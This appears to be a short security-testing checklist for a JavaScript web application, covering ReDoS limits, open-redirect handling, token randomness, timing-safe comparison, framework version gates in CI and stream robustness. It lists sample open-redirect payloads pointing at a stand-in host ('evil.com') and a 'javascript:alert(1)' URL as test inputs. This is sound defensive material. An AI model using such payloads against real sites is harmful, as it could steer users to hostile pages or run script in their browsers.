- ReDoS: test with 50k-char adversarial input completes in <100 ms.
- Open redirect: `next=//evil.com`, `/\evil.com`, `https://evil.com`, `javascript:alert(1)` all redirect to `/` or same-origin path.
- Randomness/timing: lint rule or test forbids `Math.random` in token modules; secret comparisons go through one `timingSafeEqual` helper with a unit test.
- Framework versions: a CI step fails when the lockfile holds `next`, `react-server-dom-*`, `nuxt` or `sharp` below the minimum from the current advisory.
- Islands and streams: an island called with an undeclared prop (`as`, `template`) → ignored or 400; HEAD on a streaming route returns at once and starts no producer; a socket closed in the middle does not end the process.
